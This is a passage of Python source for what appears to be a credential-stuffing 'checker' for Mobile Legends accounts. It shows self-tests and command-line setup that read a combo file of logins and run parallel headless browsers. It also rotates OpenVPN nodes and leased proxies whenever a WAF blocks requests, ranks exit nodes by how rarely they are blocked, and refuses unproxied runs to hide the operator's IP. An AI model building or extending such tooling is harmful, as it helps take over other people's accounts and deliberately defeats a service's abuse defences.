            sc.mark_check(now_t=126.0 + i_c * 1.0)
        act_up, info_up = sc.decide_action(avail_mb=2000.0, can_rotate_vpn=True, ctx_age=10, is_recycling=False, now_t=155.0)
        assert act_up == 'SCALE_UP' and info_up['new_w'] == 7, (act_up, info_up)
        await sc.set_target_workers(7, 'UP', now_t=145.0)
        _saved_w = stats.get('workers', 0)
        try:
            sc.mark_worker_dead(1)
            assert sc.live_workers() == 6 and stats['workers'] == 6
            sc.dead_workers.clear()
            # Dead active pool promotes headroom workers instead of deadlocking wait_for_slot
            sc_dl = SmartController()
            sc_dl.reset(now_t=10.0)
            sc_dl.configure_workers(min_w=1, start_w=1, max_w=2, auto_scale=True, now_t=10.0)
            sc_dl.mark_worker_dead(0)
            assert sc_dl.target_workers == 2 and await sc_dl.wait_for_slot(1, lambda: False)
            sc_dl.mark_worker_dead(1)
            assert not await sc_dl.wait_for_slot(1, lambda: False)
        finally:
            stats['workers'] = _saved_w
        # High WAF on 1-IP VPN rotates VPN rather than reducing worker count
        sc_w = SmartController()
        sc_w.reset(now_t=10.0)
        sc_w.configure_workers(min_w=2, start_w=12, max_w=12, auto_scale=True, now_t=10.0)
        for j in range(16):
            sc_w.on_outcome('WAF' if j < 12 else 'OK', resp_dt=1.5, now_t=40.0 + j * 0.5)
        act_w, _ = sc_w.decide_action(avail_mb=3000.0, can_rotate_vpn=True, ctx_age=50, is_recycling=False, now_t=56.0)
        assert act_w == 'ROTATE_VPN' and sc_w.target_workers == 12, (act_w, sc_w.target_workers)
        act_ram, _ = sc_w.decide_action(avail_mb=200.0, can_rotate_vpn=False, ctx_age=10, is_recycling=False, now_t=70.0)
        assert act_ram == 'RECYCLE_BROWSER' and sc_w.target_workers == 12, (act_ram, sc_w.target_workers)
        sc_w.last_heal_t = 0.0
        sc_w.stalls.clear()
        sc_w.record_stall('waf', 4.0, now_t=75.0)
        sc_w.record_stall('lock', 3.0, now_t=75.0)
        act_nolock, _ = sc_w.decide_action(avail_mb=3000.0, can_rotate_vpn=False, ctx_age=500, is_recycling=False, now_t=76.0)
        assert act_nolock == 'NONE', act_nolock
        assert _vpnpool_slot_from_proxy({'server': 'socks5://10.200.4.2:1080'}) == 4
        assert _vpnpool_slot_from_proxy({'server': 'http://1.2.3.4:8080'}) == 0
        assert (
            _calc_multi_vpn_slots(11) == 11
            and _calc_multi_vpn_slots(10) == 10
            and _calc_multi_vpn_slots(3) == 3
            and _calc_multi_vpn_slots(1) == 1
            and _calc_multi_vpn_slots(60) == 48
        )
        assert _calc_browser_count(12, 5200.0, no_swap=True) == 4
        assert _calc_browser_count(2, 5200.0, no_swap=True) == 2
        assert _calc_browser_count(2, 800.0, no_swap=True) == 1
        # Gate wait_for_slot wakes when target_workers scales up
        await sc.set_target_workers(4, 'DN')
        async def _wake_up():
            await asyncio.sleep(0.05)
            await sc.set_target_workers(6, 'UP')
        _wt = asyncio.create_task(_wake_up())
        assert await sc.wait_for_slot(4, lambda: False)
        await _wt
        # Plateau calibration lowers stale inflated session_peak after 3 healthy slower nodes
        sc2 = SmartController()
        sc2.reset(now_t=10.0)
        sc2.session_peak = 3.0
        for n_i in range(3):
            base_t = 20.0 + n_i * 30.0
            sc2.node_start_t = base_t
            sc2.node_checks = 15
            sc2.node_waf = 0
            sc2.node_tmo = 0
            sc2.stalls.clear()
            sc2.resume(now_t=base_t + 20.0)
        assert sc2.session_peak < 3.0, sc2.session_peak
        # Persistent VPN node reputation ranking
        with tempfile.TemporaryDirectory() as _td2:
            vc_rep = VpnCoordinator(waf_threshold=2, waf_cooldown=3.0, ip_check=False)
            vc_rep.ovpn_dir = _td2
            vc_rep.ovpn_files = [os.path.join(_td2, 'sg_udp.ovpn'), os.path.join(_td2, 'nl_udp.ovpn')]
            vc_rep.record_node_perf(vc_rep.ovpn_files[0], rate=0.6, waf_ratio=0.4)
            vc_rep.record_node_perf(vc_rep.ovpn_files[1], rate=2.8, waf_ratio=0.02)
            vc_rep2 = VpnCoordinator(waf_threshold=2, waf_cooldown=3.0, ip_check=False)
            vc_rep2.ovpn_dir = _td2
            vc_rep2.node_scores = vc_rep2._load_node_scores()
            vc_rep2.ovpn_files = list(vc_rep.ovpn_files)
            assert vc_rep2.node_score(vc_rep.ovpn_files[1]) > vc_rep2.node_score(vc_rep.ovpn_files[0])
            assert vc_rep2._pick_next_ovpn().endswith('nl_udp.ovpn')
            # Penalizing failing node puts it on cooldown so _pick_next_ovpn switches to sg_udp.ovpn
            vc_rep2.cur_ovpn_cfg = vc_rep.ovpn_files[1]
            vc_rep2._penalize_current_ovpn()
            assert vc_rep2.node_score(os.path.join(_td2, 'unseen_udp.ovpn')) == 0.0
            vc_rep2.ovpn_penalties[vc_rep2._ovpn_group_key(os.path.join(_td2, 'unseen_udp.ovpn'))] = 1
            assert vc_rep2.node_score(os.path.join(_td2, 'unseen_udp.ovpn')) < 0.0
            assert vc_rep2._pick_next_ovpn().endswith('sg_udp.ovpn')
        vc.ovpn_files = []
        vc.ovpn_failed = True
        try:
            await vc.ensure_ovpn_alive(None, stats)
            raise AssertionError("ensure_ovpn_alive must fail when ovpn_failed=True")
        except RuntimeError:
            pass
        # 7. ufasproxy gateway client integration self-test
        import http.server as _http_srv
        _gw_calls = []
        _gw_uas = []
        class _MockGwHandler(_http_srv.BaseHTTPRequestHandler):
            def log_message(self, fmt, *a): pass
            def do_POST(self):
                ln = int(self.headers.get('Content-Length') or 0)
                raw_b = self.rfile.read(ln).decode('utf-8') if ln > 0 else '{}'
                _gw_calls.append((self.path, self.headers.get('Authorization', ''), json.loads(raw_b)))
                _gw_uas.append(self.headers.get('User-Agent', ''))
                if self.path == '/lease':
                    body_req = _gw_calls[-1][2]
                    if body_req.get('count') == 99:
                        resp_c, resp_p = 409, {'ok': False, 'error': 'insufficient capacity'}
                    else:
                        resp_c, resp_p = 200, {
                            'lease_id': 'lease-test-1',
                            'proxies': [f'http://u1:p1@127.0.0.1:{self.server.server_port}', 'http://u2:p2@127.0.0.1:20002'],
                            'expires_at': time.time() + 180.0,
                        }
                elif self.path == '/heartbeat':
                    resp_c, resp_p = 200, {'ok': True, 'expires_at': time.time() + 180.0}
                elif self.path == '/rotate':
                    _req_p = _gw_calls[-1][2].get('proxy', '')
                    if '20002' in _req_p:
                        resp_c, resp_p = 503, {'ok': False, 'error': 'rotate failed'}
                    elif '20003' in _req_p and sum(1 for p_c, _, b_c in _gw_calls if p_c == '/rotate' and '20003' in b_c.get('proxy', '')) == 1:
                        resp_c, resp_p = 502, {'ok': False, 'error': 'bad gateway'}
                    elif '20004' in _req_p:
                        resp_c, resp_p = 502, {'ok': False, 'error': 'bad gateway'}
                    else:
                        _rot_out = _req_p.replace('u1:p1@', 'u9:p9@', 1) if 'u1:p1@' in _req_p else _req_p.replace('u3:p3@', 'u3b:p3b@', 1)
                        resp_c, resp_p = 200, {'ok': True, 'proxy': _rot_out}
                elif self.path == '/release':
                    resp_c, resp_p = 200, {'ok': True, 'released': 2}
                else:
                    resp_c, resp_p = 404, {'ok': False, 'error': 'not found'}
                out_b = json.dumps(resp_p).encode('utf-8')
                self.send_response(resp_c)
                self.send_header('Content-Type', 'application/json')
                self.send_header('Content-Length', str(len(out_b)))
                self.end_headers()
                self.wfile.write(out_b)
        _gw_srv = _http_srv.ThreadingHTTPServer(('127.0.0.1', 0), _MockGwHandler)
        _gw_thr = threading.Thread(target=_gw_srv.serve_forever, daemon=True)
        _gw_thr.start()
        _saved_vpncfg = {k: (v.copy() if isinstance(v, (dict, set)) else v) for k, v in _VPNPOOL_CFG.items()}
        _saved_http_proxy = os.environ.get('HTTP_PROXY')
        _saved_http_proxy_lo = os.environ.get('http_proxy')
        try:
            os.environ['HTTP_PROXY'] = 'http://127.0.0.1:9'
            os.environ['http_proxy'] = 'http://127.0.0.1:9'
            _gw_url = f"http://127.0.0.1:{_gw_srv.server_port}"
            st409, d409 = await _gw_api_call(_gw_url, 'tok-abc', 'POST', '/lease', {'count': 99})
            assert st409 == 409 and d409.get('ok') is False
            st200, d200 = await _gw_api_call(_gw_url, 'tok-abc', 'POST', '/lease', {'count': 2, 'ttl_s': 180, 'client': 'selftest'})
            assert st200 == 200 and d200['lease_id'] == 'lease-test-1' and len(d200['proxies']) == 2
            assert _gw_calls[-1][1] == 'Bearer tok-abc' and _gw_uas[-1] == 'ufasproxy-agent/1.0'
            _raw_api_p = d200['proxies'][0]
            _parsed_api_p = parse_proxy(_raw_api_p)
            assert _parsed_api_p is not None
            _VPNPOOL_CFG.update({
                'api_url': _gw_url, 'api_token': 'tok-abc', 'api_lease_id': 'lease-test-1',
                'api_lease_dead': False, 'dead_proxies': set(),
                'proxy_urls': {(_parsed_api_p['server'], _parsed_api_p['username']): _raw_api_p},
                'cooldown': {}, 'rotating': set(), 'tasks': set(), 'lock': None,
            })
            # Unmanaged proxy must be ignored by _maybe_rotate_vpnpool_slot
            _maybe_rotate_vpnpool_slot({'server': 'http://1.2.3.4:8080'})
            assert 'http://1.2.3.4:8080' not in _VPNPOOL_CFG['rotating'] and not _VPNPOOL_CFG['tasks']
            # API proxy triggers POST /rotate and resets _PROXY_FAILS
            _pk_api = (_parsed_api_p['server'], _parsed_api_p['username'])
            _PROXY_FAILS[_pk_api] = 3
            _maybe_rotate_vpnpool_slot(_parsed_api_p)
            if _VPNPOOL_CFG['tasks']:
                await asyncio.gather(*list(_VPNPOOL_CFG['tasks']), return_exceptions=True)
            assert _PROXY_FAILS.get(_pk_api, -1) == 0
            assert _parsed_api_p['server'] not in _VPNPOOL_CFG['rotating']
            assert any('/rotate' == p and b.get('proxy') == _raw_api_p and b.get('lease_id') == 'lease-test-1' for p, _, b in _gw_calls)
            assert _parsed_api_p.get('username') == 'u9' and _parsed_api_p.get('password') == 'p9'
            assert (_parsed_api_p['server'], 'u9') in _VPNPOOL_CFG['proxy_urls']
            assert any(f"API slot #{_gw_srv.server_port} rotated" in ln for ln in _LIVE_LOGS)
            _api_cd_rem = _VPNPOOL_CFG['cooldown'].get((_parsed_api_p['server'], 'u9'), 0.0) - time.monotonic()
            assert 40.0 <= _api_cd_rem <= 50.0, f"API rotate cooldown unexpected: {_api_cd_rem}"
            _VPNPOOL_CFG['cooldown'].clear()
            # WAF/blocked reason forwarding & throttled ok_rot cooldowns (15s escalating on repeat waf_blocked)
            _VPNPOOL_CFG.setdefault('rot_waf_blk', {}).clear()
            _maybe_rotate_vpnpool_slot(_parsed_api_p, reason='waf_blocked')
            if _VPNPOOL_CFG['tasks']:
                await asyncio.gather(*list(_VPNPOOL_CFG['tasks']), return_exceptions=True)
            assert any('/rotate' == p and b.get('reason') == 'waf_blocked' for p, _, b in _gw_calls)
            _waf_blk_cd = _VPNPOOL_CFG['cooldown'].get((_parsed_api_p['server'], _parsed_api_p['username']), 0.0) - time.monotonic()
            assert 12.0 <= _waf_blk_cd <= 16.0, f"waf_blocked rotate cooldown unexpected: {_waf_blk_cd}"
            _VPNPOOL_CFG['cooldown'].clear()
            _maybe_rotate_vpnpool_slot(_parsed_api_p, reason='waf_blocked')
            if _VPNPOOL_CFG['tasks']:
                await asyncio.gather(*list(_VPNPOOL_CFG['tasks']), return_exceptions=True)
            _waf_blk_cd2 = _VPNPOOL_CFG['cooldown'].get((_parsed_api_p['server'], _parsed_api_p['username']), 0.0) - time.monotonic()
            assert 20.0 <= _waf_blk_cd2 <= 24.0, f"repeat waf_blocked rotate cooldown unexpected: {_waf_blk_cd2}"
            _VPNPOOL_CFG['cooldown'].clear()
            _maybe_rotate_vpnpool_slot(_parsed_api_p, reason='waf')
            if _VPNPOOL_CFG['tasks']:
                await asyncio.gather(*list(_VPNPOOL_CFG['tasks']), return_exceptions=True)
            assert any('/rotate' == p and b.get('reason') == 'waf' for p, _, b in _gw_calls)
            _waf_cd = _VPNPOOL_CFG['cooldown'].get((_parsed_api_p['server'], _parsed_api_p['username']), 0.0) - time.monotonic()
            assert 8.0 <= _waf_cd <= 12.5, f"waf rotate cooldown unexpected: {_waf_cd}"
            _VPNPOOL_CFG['cooldown'].clear()
            # Probe HTTP status parity (405 WAF block must fail just like server.py)
            assert _probe_ok_http_code(200) is True and _probe_ok_http_code(405) is False and _probe_ok_http_code(429) is False
            # 503 on /rotate temporarily quarantines slot in dead_proxies/dead_until without popping proxy_urls or killing lease; heartbeat sync recovers it
            _dead_raw = d200['proxies'][1]
            _dead_p = parse_proxy(_dead_raw)
            assert _dead_p is not None
            _dead_pk = (_dead_p['server'], _dead_p['username'])
            _VPNPOOL_CFG['proxy_urls'][_dead_pk] = _dead_raw
            _maybe_rotate_vpnpool_slot(_dead_p)
            if _VPNPOOL_CFG['tasks']:
                await asyncio.gather(*list(_VPNPOOL_CFG['tasks']), return_exceptions=True)
            assert sum(1 for p_c, _, b_c in _gw_calls if p_c == '/rotate' and '20002' in b_c.get('proxy', '')) == 1
            assert _dead_pk in _VPNPOOL_CFG['dead_proxies'] and _dead_p['server'] not in _VPNPOOL_CFG['dead_proxies']
            assert _dead_pk in _VPNPOOL_CFG['proxy_urls'] and _dead_pk in _VPNPOOL_CFG.get('dead_until', {})
            _dead_rem = _VPNPOOL_CFG['dead_until'][_dead_pk] - time.monotonic()
            assert 30.0 <= _dead_rem <= 36.0, f"503 quarantine TTL unexpected: {_dead_rem}"
            assert _VPNPOOL_CFG.get('api_lease_dead') is False
            _rec_n, _ = _sync_vpnpool_heartbeat({'ok': True, 'proxies': [_dead_raw], 'dead_proxies': []}, live_pool=[_dead_p])
            assert _rec_n == 1 and _dead_pk not in _VPNPOOL_CFG['dead_proxies'] and _dead_pk not in _VPNPOOL_CFG.get('dead_until', {})
            # Transient 502 on /rotate retries once without incrementing rot_503, and failed 502 keeps slot alive with short cooldown
            _raw_502_ok = 'http://u3:p3@127.0.0.1:20003'
            _p502_ok = parse_proxy(_raw_502_ok)
            assert _p502_ok is not None
            _pk502_ok = (_p502_ok['server'], _p502_ok['username'])
            _VPNPOOL_CFG['proxy_urls'][_pk502_ok] = _raw_502_ok
            _maybe_rotate_vpnpool_slot(_p502_ok)
            if _VPNPOOL_CFG['tasks']:
                await asyncio.gather(*list(_VPNPOOL_CFG['tasks']), return_exceptions=True)
            assert _p502_ok.get('username') == 'u3b' and _pk502_ok not in _VPNPOOL_CFG['dead_proxies']
            assert not _VPNPOOL_CFG['rot_503'].get(_pk502_ok)
            _raw_502_fail = 'http://u4:p4@127.0.0.1:20004'
            _p502_fail = parse_proxy(_raw_502_fail)
            assert _p502_fail is not None
            _pk502_fail = (_p502_fail['server'], _p502_fail['username'])
            _VPNPOOL_CFG['proxy_urls'][_pk502_fail] = _raw_502_fail
            _PROXY_FAILS[_pk502_fail] = 3
            _maybe_rotate_vpnpool_slot(_p502_fail)
            if _VPNPOOL_CFG['tasks']:
                await asyncio.gather(*list(_VPNPOOL_CFG['tasks']), return_exceptions=True)
            assert _pk502_fail not in _VPNPOOL_CFG['dead_proxies'] and _pk502_fail in _VPNPOOL_CFG['proxy_urls']
            assert not _VPNPOOL_CFG['rot_503'].get(_pk502_fail) and _PROXY_FAILS.get(_pk502_fail) == 2
            _fail_cd_rem = _VPNPOOL_CFG['cooldown'].get(_pk502_fail, 0.0) - time.monotonic()
            assert 0.0 < _fail_cd_rem <= 3.05, f"Failed rotate cooldown too long: {_fail_cd_rem}"
            # Headroom wait_for_slot exits promptly without sleeping when api_lease_dead is set
            _VPNPOOL_CFG['api_lease_dead'] = True
            _PERF.configure_workers(min_w=1, start_w=1, max_w=2, auto_scale=False)
            assert (await asyncio.wait_for(_PERF.wait_for_slot(1, lambda: bool(_VPNPOOL_CFG.get('api_lease_dead'))), timeout=0.5)) is False
            _VPNPOOL_CFG['api_lease_dead'] = False
            # token.env / .env loader respects process env priority
            with tempfile.TemporaryDirectory() as _td_env:
                open(os.path.join(_td_env, 'token.env'), 'w', encoding='utf-8').write("UFASPROXY_TOKEN='tok-file'\nUFASPROXY_URL=http://10.0.0.5:8080\n")
                _sv_tok = os.environ.pop('UFASPROXY_TOKEN', None)
                _sv_url = os.environ.pop('UFASPROXY_URL', None)
                try:
                    _ge1 = _load_gw_env(_td_env)
                    assert _ge1.get('UFASPROXY_TOKEN') == 'tok-file' and _ge1.get('UFASPROXY_URL') == 'http://10.0.0.5:8080'
                    os.environ['UFASPROXY_TOKEN'] = 'tok-env'
                    _ge2 = _load_gw_env(_td_env)
                    assert _ge2.get('UFASPROXY_TOKEN') == 'tok-env'
                finally:
                    if _sv_tok is None: os.environ.pop('UFASPROXY_TOKEN', None)
                    else: os.environ['UFASPROXY_TOKEN'] = _sv_tok
                    if _sv_url is None: os.environ.pop('UFASPROXY_URL', None)
                    else: os.environ['UFASPROXY_URL'] = _sv_url
            # Local vpn_pool.sh proxy triggers bash rotate <slot> and resets _PROXY_FAILS
            with tempfile.TemporaryDirectory() as _td_loc:
                _loc_out = os.path.join(_td_loc, 'vpn_proxies.txt')
                _loc_srv = 'socks5://10.200.4.2:1080'
                open(_loc_out, 'w', encoding='utf-8').write(_loc_srv + '\n')
                _VPNPOOL_CFG.update({'sh': '/tmp/vpn_pool.sh', 'started': True, 'out_file': _loc_out})
                _PROXY_FAILS[(_loc_srv, '')] = 3
                _orig_cse = asyncio.create_subprocess_exec
                _loc_cmds = []
                class _FakeProc:
                    pid = 99999
                    returncode = 0
                    async def communicate(self): return b'', b''
                async def _mock_cse(*cmd, **kw):
                    _loc_cmds.append(cmd)
                    return _FakeProc()
                asyncio.create_subprocess_exec = _mock_cse
                try:
                    _maybe_rotate_vpnpool_slot({'server': _loc_srv})
                    if _VPNPOOL_CFG['tasks']:
                        await asyncio.gather(*list(_VPNPOOL_CFG['tasks']), return_exceptions=True)
                finally:
                    asyncio.create_subprocess_exec = _orig_cse
                    _VPNPOOL_CFG.update({'sh': '', 'started': False, 'out_file': ''})
                assert _loc_cmds and list(_loc_cmds[0]) == ['bash', '/tmp/vpn_pool.sh', 'rotate', '4']
                assert _PROXY_FAILS.get((_loc_srv, ''), -1) == 0
                assert _loc_srv not in _VPNPOOL_CFG['rotating']
            st_hb, d_hb = await _gw_api_call(_gw_url, 'tok-abc', 'POST', '/heartbeat', {'lease_id': 'lease-test-1'})
            assert st_hb == 200 and d_hb.get('ok') is True
            _emergency_cleanup()
            assert _VPNPOOL_CFG.get('api_lease_id', '') == ''
            _emergency_cleanup()
            _rel_calls = [c for c in _gw_calls if c[0] == '/release']
            assert len(_rel_calls) == 1 and _rel_calls[0][2].get('lease_id') == 'lease-test-1'
        finally:
            if _saved_http_proxy is None: os.environ.pop('HTTP_PROXY', None)
            else: os.environ['HTTP_PROXY'] = _saved_http_proxy
            if _saved_http_proxy_lo is None: os.environ.pop('http_proxy', None)
            else: os.environ['http_proxy'] = _saved_http_proxy_lo
            _VPNPOOL_CFG.clear()
            _VPNPOOL_CFG.update(_saved_vpncfg)
            _PROXY_FAILS.clear()
            _PROXY_WAF_STREAK.clear()
            _gw_srv.shutdown()
            _gw_srv.server_close()
        print("[✓] All self-tests passed successfully!")
        return

    global DEBUG, HEADLESS, NUM_CONTEXTS, TWO_TAB, PROXY_ENABLED, PROXY_FILE, OUTPUT_DIR, _TUI_ACTIVE, _pw_instance, _driver_pid, _lookup_exec, TRACK_BYTES, _ACTIVE_TABS, _METER_PROXY, _PROXY_BRIDGE, _STATUS_FLUSH_CB, _CACHE_SAVE_TASK
    TWO_TAB = bool(args.two_tab)
    if getattr(args, 'track_bytes', False):
        TRACK_BYTES = True
    auto_two_tab = False

    if args.test_ovpn_only:
        ovpn_dir_t = args.vpn_ovpn_dir
        if not ovpn_dir_t:
            _d_list = _discover_ovpn_dirs(BASE)
            if len(_d_list) > 1 and _IS_TTY:
                print(f"  {c(CYAN)}OpenVPN folder list:{W}")
                for idx_d, (lbl_d, path_d, cnt_d) in enumerate(_d_list, 1):
                    auth_tag = f" {c(GREEN)}auth✓{W}" if _has_ovpn_auth(path_d) else ""
                    print(f"    {c(WHITE)}[{idx_d}]{W} {lbl_d} {c(GRAY)}({cnt_d} .ovpn){W}{auth_tag}")
                sel = ask(f"Select VPN folder to test (1-{len(_d_list)} / path)", "1")
                ovpn_dir_t = _d_list[int(sel) - 1][1] if (sel.isdigit() and 1 <= int(sel) <= len(_d_list)) else _resolve_ovpn_dir_input(sel)
            elif _d_list:
                ovpn_dir_t = _d_list[0][1]
        if not ovpn_dir_t:
            p_out(f"{c(RED)}[!] Provide --vpn-ovpn-dir <folder>{W}")
            return
        vc_t = None
        try:
            vc_t = VpnCoordinator(
                ip_check=not bool(args.no_vpn_ip_check),
                ovpn_dir=ovpn_dir_t, ovpn_auth=args.vpn_ovpn_auth,
            )
            await vc_t.probe_ovpns(use_cache=False)
        except RuntimeError as ve:
            p_out(f"{c(RED)}[!] {ve}{W}")
        finally:
            if vc_t is not None:
                await vc_t.stop_ovpn()
                await vc_t.restore_warp_if_needed()
        return

    combo_path = ''
    _w_raw = str(args.workers or '').strip().lower()
    auto_workers = (_w_raw == 'auto')
    _w_arg = int(_w_raw) if _w_raw.isdigit() else 0
    workers = 2 if _PLAT['is_android'] else 4
    hw_info = _detect_vps_hw()
    vpn_cmd = args.vpn_cmd
    vpn_wait = bool(args.vpn_wait)
    _gw_env = _load_gw_env()
    _env_api_url = '' if (args.no_proxy or args.proxy_file or (args.vpn_ovpn_dir or '').strip() or vpn_cmd or vpn_wait) else _gw_env.get('UFASPROXY_URL', '')
    vpn_api_url = '' if args.no_proxy else (args.vpn_api_url or _env_api_url).strip()
    if vpn_api_url and '://' not in vpn_api_url:
        vpn_api_url = 'http://' + vpn_api_url
    vpn_api_url = vpn_api_url.rstrip('/')
    vpn_api_token = (args.vpn_api_token or _gw_env.get('UFASPROXY_TOKEN', '')).strip()
    if not vpn_api_token and vpn_api_url and '/api/v1/agent/vpn' in urllib.parse.urlsplit(vpn_api_url).path.lower():
        vpn_api_token = _gw_env.get('AGENT_TOKEN', '').strip()
    waf_cooldown = max(3.0, float(args.waf_cooldown))
    vpn_waf_threshold = max(1, int(args.vpn_waf_threshold))
    vpn_rotate_every = max(0, int(args.vpn_rotate_every))
    vpn_ip_check = not bool(args.no_vpn_ip_check)
    ovpn_dir = (args.vpn_ovpn_dir or '').strip()
    skip_ovpn_test = bool(args.skip_ovpn_test)
    multi_vpn_slots = 0
    multi_vpn_dir = ''
    multi_vpn_sh = ''
    multi_vpn_started = False
    _PROXY_LOAD.clear()
    _LEASED_PROXIES_MEM.clear()
    stats['exit_reason'] = ''
    _VPNPOOL_CFG.update({
        'sh': '', 'started': False, 'out_file': '', 'lock': None,
        'cooldown': {}, 'rotating': set(), 'tasks': set(),
        'api_url': '', 'api_token': '', 'api_lease_id': '', 'api_lease_dead': False,
        'exit_reason': '', 'lease_mode': 'vpn', 'slot_modes': [],
        'proxy_urls': {}, 'dead_proxies': set(), 'dead_until': {}, 'rot_503': {}, 'rot_502': {}, 'rot_waf_blk': {},
    })

    if args.out:
        OUTPUT_DIR = os.path.abspath(args.out) if os.path.isabs(args.out) else os.path.join(BASE, args.out)

    if args.no_prompt or (args.combo and (_w_arg > 0 or auto_workers)):
        combo_path = args.combo or os.path.join(BASE, 'combo.txt')
        default_w = 2 if _PLAT['is_android'] else 4
        if auto_workers:
            workers = hw_info['hw_max']
            auto_two_tab = (args.two_tab is None) and not int(getattr(args, 'tabs', 0) or 0)
        else:
            workers = max(1, min(30, _w_arg or default_w))
        HEADLESS = args.headless if args.headless is not None else True
        DEBUG = args.debug
        if args.proxy_file:
            PROXY_ENABLED = True
            if os.path.exists(args.proxy_file):
                PROXY_FILE = os.path.abspath(args.proxy_file)
            elif os.path.exists(os.path.join(BASE, 'input', args.proxy_file)):
                PROXY_FILE = os.path.join(BASE, 'input', args.proxy_file)
            elif os.path.exists(os.path.join(BASE, args.proxy_file)):
                PROXY_FILE = os.path.join(BASE, args.proxy_file)
            elif os.path.exists(os.path.join(PROJECT_ROOT, args.proxy_file)):
                PROXY_FILE = os.path.join(PROJECT_ROOT, args.proxy_file)
            else:
                PROXY_FILE = os.path.abspath(args.proxy_file)
        elif vpn_api_url:
            PROXY_ENABLED = True
        else:
            PROXY_ENABLED = False
        if not (PROXY_ENABLED or ovpn_dir or vpn_cmd or vpn_wait or args.allow_direct):
            p_out(f"{c(RED)}[!] No proxy/VPN configured in automated run (--allow-direct not set) — aborting to protect host IP.{W}")
            return
    else:
        ovpn_dirs = _discover_ovpn_dirs(BASE)
        if ovpn_dir:
            _ov_resolved = _resolve_ovpn_dir_input(ovpn_dir)
            avail_ovpn = _count_ovpn_files(_ov_resolved)
            _folder_info = f"{avail_ovpn} .ovpn ready"
        else:
            avail_ovpn = sum(cnt for _, _, cnt in ovpn_dirs)
            _folder_info = f"{avail_ovpn} .ovpn · {len(ovpn_dirs)} folder"
        if _IS_TTY:
            os.system("cls" if os.name == "nt" else "clear")
        _sub_hdr = (
            f"API Proxy Server ({vpn_api_url})" if vpn_api_url else (
                f"OpenVPN Auto-Rotate ({_folder_info})" if avail_ovpn > 0
                else "Direct / External VPN Mode"
            )
        )
        _print_box("", [
            f"  {c(WHITE)}{BD}* MLBB FAST CHECKER v9.0 OPENVPN *{W}",
            f"  {c(GRAY)}Platform: {_PLAT['tag']} ({_PLAT['arch']}) - {_sub_hdr}{W}",
        ], bc=CYAN)
        input_dir = os.path.join(BASE, 'input')
        default_combo = os.path.join(input_dir, 'combo.txt')
        if not os.path.exists(default_combo) and os.path.isdir(input_dir):
            cand_inputs = [
                os.path.join(input_dir, fn) for fn in os.listdir(input_dir)
                if os.path.isfile(os.path.join(input_dir, fn)) and 'prox' not in fn.lower() and not fn.startswith('.')
            ]
            if cand_inputs:
                default_combo = max(cand_inputs, key=os.path.getmtime)
        if not os.path.exists(default_combo):
            default_combo = os.path.join(PROJECT_ROOT, 'Base', 'combo.txt')
        if not os.path.exists(default_combo):
            default_combo = os.path.join(BASE, 'combo.txt')
        combo_path = ask("Combo file ", args.combo or default_combo)
        if not os.path.isabs(combo_path):
            for cand in (os.path.join(BASE, 'input', combo_path), os.path.join(BASE, combo_path)):
                if os.path.exists(cand):
                    combo_path = cand
                    break

        rec_w = 2 if _PLAT['is_android'] else 4
        workers_str = ask("Worker threads (1-30 / auto)", "auto").strip().lower()
        if workers_str in ('', 'auto', 'a'):
            auto_workers = True
            workers = hw_info['hw_max']
            _tt_def = str(args.tabs) if getattr(args, 'tabs', 0) in (1, 2, 3) else ("2" if args.two_tab is True else ("1" if args.two_tab is False else "auto"))
            _tt_ans = ask("Tabs per context (1=0 lock / 2 / 3 / auto)", _tt_def).strip().lower()
            if _tt_ans in ('1', 'n', 'no'):
                args.tabs = 1
                TWO_TAB = False
                auto_two_tab = False
            elif _tt_ans in ('2', '3', 'y', 'yes'):
                args.tabs = 3 if _tt_ans == '3' else 2
                TWO_TAB = True
                auto_two_tab = False
            else:
                args.tabs = 0
                auto_two_tab = True
        else:
            auto_workers = False
            workers = max(1, min(30, int(workers_str) if workers_str.isdigit() else rec_w))
            _t_def = str(args.tabs) if getattr(args, 'tabs', 0) in (1, 2, 3) else ("2" if args.two_tab else "1")
            _t_ans = ask("Tabs per context (1=0 lock / 2 / 3)", _t_def).strip().lower()
            if _t_ans in ('2', '3', 'y', 'yes'):
                args.tabs = 3 if _t_ans == '3' else 2
            else:
                args.tabs = 1
            TWO_TAB = (args.tabs >= 2)
        if (not _PLAT['is_termux_native']) and (auto_workers or workers > 1):
            _br_def = str(args.browsers) if getattr(args, 'browsers', 0) > 0 else ("auto" if auto_workers else (str(min(workers, 8)) if getattr(args, 'tabs', 0) == 1 else "auto"))
            _br_ans = ask("Browser processes (1-8 / auto)", _br_def).strip().lower()
            if _br_ans.isdigit():
                args.browsers = max(1, min(8, int(_br_ans)))
            elif _br_ans in ('', 'auto', 'a'):
                args.browsers = 0
        if args.headless is None:
            HEADLESS = ask_yn("Headless mode? (hide browser window)", default='y')
        else:
            HEADLESS = args.headless
        DEBUG = bool(args.debug)
        PROXY_ENABLED = False
        if args.proxy_file:
            PROXY_ENABLED = True
            if os.path.exists(args.proxy_file):
                PROXY_FILE = os.path.abspath(args.proxy_file)
            elif os.path.exists(os.path.join(BASE, 'input', args.proxy_file)):
                PROXY_FILE = os.path.join(BASE, 'input', args.proxy_file)
            elif os.path.exists(os.path.join(BASE, args.proxy_file)):
                PROXY_FILE = os.path.join(BASE, args.proxy_file)
            elif os.path.exists(os.path.join(PROJECT_ROOT, args.proxy_file)):
                PROXY_FILE = os.path.join(PROJECT_ROOT, args.proxy_file)
            else:
                PROXY_FILE = os.path.abspath(args.proxy_file)
        elif vpn_api_url and not args.no_proxy:
            PROXY_ENABLED = True
            if not vpn_api_token:
                vpn_api_token = ask("Bearer token ufasproxy", _gw_env.get('UFASPROXY_TOKEN', '')).strip()
        if (not PROXY_ENABLED) and (not args.no_proxy) and not vpn_cmd and not vpn_wait:
            if not ovpn_dir:
                _default_gw_url = _gw_env.get('UFASPROXY_URL', '') or ('http://127.0.0.1:8080' if os.path.isfile(os.path.join(BASE, 'server.py')) else '')
                if ovpn_dirs:
                    print(f"  {c(GRAY)}VPN Mode: [1] OpenVPN Auto ({avail_ovpn} .ovpn, {len(ovpn_dirs)} folders)  [2] Manual VPN  [3] API Proxy Server (ufasproxy){W}")
                    v_mode = ask("Select network mode (1-3)", "3" if _gw_env.get('UFASPROXY_URL') else "1").strip()
                else:
                    print(f"  {c(GRAY)}VPN Mode: [1] OpenVPN (.ovpn manual)  [2] Manual VPN  [3] API Proxy Server (ufasproxy){W}")
                    v_mode = ask("Select network mode (1-3)", "3" if _default_gw_url else "2").strip()
                if v_mode == "3":
                    _raw_u = ask("ufasproxy gateway URL (e.g. http://IP:8080)", _default_gw_url).strip()
                    if _raw_u:
